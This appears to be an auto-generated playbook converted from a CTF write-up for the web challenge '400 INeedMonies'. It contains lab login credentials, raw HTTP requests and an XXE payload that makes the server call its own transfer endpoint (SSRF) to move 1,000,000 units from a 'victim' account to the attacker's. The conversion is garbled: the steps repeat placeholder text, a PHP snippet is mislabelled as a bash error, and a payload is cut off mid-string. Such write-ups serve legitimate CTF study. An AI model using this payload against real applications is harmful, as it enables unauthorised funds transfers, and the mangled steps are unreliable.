---
id: challenge-400-ineedmonies-5c484f
name: 400 INeedMonies
description: Solution ======== This challenge was the conclusion of a series of challenges, all connected together through a story, and so you need some information collected in the previous ones. The first step is to login in the application and understand how it works. You can login using the credentials nakemeigbo1@sapo.pt:h9AvhRDPDKSfxpBqfMer9FzD, obtained in the previous challenge. You also know, from other previous challenge, that your victim is bruce@shaydmail.org. Your account has already some balance, so you can use it to test the application. Transfer 1 bitcoin to bruce@shaydmail.org and notice t
category: web
triggers: [400 ineedmonies, ssrf, ctf challenges, ineedmonies]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf-challenges-461739ebb41a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 400 INeedMonies

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf-challenges-461739ebb41a.json` (`TECH-0D3038656A77A95A`)
**Source validation:** `imported`

## When to use

- 400 INeedMonies
- ssrf
- CTF Challenges

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: POST /operations.php HTTP/1.1 Host: localhost:8050 User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.12; rv:49.0) Gecko/20100101 Firefox/49.0 Accept: */* Accept-Language: pt,en-US;q=0.7,en;q=0.3 Accept-Encoding: gzip, deflate Content-Type: application/x-www-form-urlencoded; charset=UTF-8 X-Requested-With: XMLHttpRequest Referer: http://localhost:8050/account.php Content-Length: 253 Cookie: PHPSESSID=cda8441cc2e3122cfe048fcc587e0dff DNT: 1 Connection: close xml=%3C%3Fxml+version%3D'1.0'+encoding%3D'ISO-8859-1'%3F%3E%3Ctransfer%3E%3Cto%3Ebruce%40shaydmail.org%3C%2Fto%3E%3Cfrom%3Enakemeigbo1%40sapo.pt%3C%2Ffrom%3E%3Camount%3E1%3C%2Famount%3E%3Cid%3Ecda8441cc2e3122cfe048fcc587e0dff%3C%2Fid%3E%3C%2Ftransfer%3E

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: bruce@shaydmail.org nakemeigbo1@sapo.pt 1 cda8441cc2e3122cfe048fcc587e0dff

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
Error near line 20:

if (!account->get($from)) {
   throw new Exception('Invalid account');
}

// transfer between 2 accounts
$endpoint .= "/transfer.php?from=$from&to=$to&amount=$amount&id=$id";
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: POST /operations.php HTTP/1.1 Host: localhost:8050 User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.12; rv:49.0) Gecko/20100101 Firefox/49.0 Accept: */* Accept-Language: pt,en-US;q=0.7,en;q=0.3 Accept-Encoding: gzip, deflate Content-Type: application/x-www-form-urlencoded; charset=UTF-8 X-Requested-With: XMLHttpRequest Referer: http://localhost:8050/account.php Content-Length: 523 Cookie: PHPSESSID=cda8441cc2e3122cfe048fcc587e0dff DNT: 1 Connection: close xml=%3C%3Fxml%20version%3D%271.0%27%20encoding%3D%27ISO-8859-1%27%3F%3E%3C!DOCTYPE%20xxx%20%5B%3C!ENTITY%20xxe%20SYSTEM%20%22http%3A%2F%2Flocalhost%2Ftransfer.php%3Fto%3Dnakemeigbo1%40sapo.pt%26from%3Dbruce%40shaydmail.org%26amount%3D1000000%26id%3Dcda8441cc2e3122cfe048fcc587e0dff%22%20%3E%5D%3E%3Ctransfer%3E%3Ca%3E%26xxe%3B%3C%2Fa%3E%3Cto%3Ebruce%40shaydmail.org%3C%2Fto%3E%3Cfrom%3Enakemeigbo1%40sapo.pt%3C%2Ffrom%3E%3Camount%3E1%3C%2Famount%3E%3Cid%3Ecda84

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: ]> &xxe; bruce@shaydmail.org nakemeigbo1@sapo.pt 1 cda8441cc2e3122cfe048fcc587e0dff

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** success. Refresh to update your balance

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
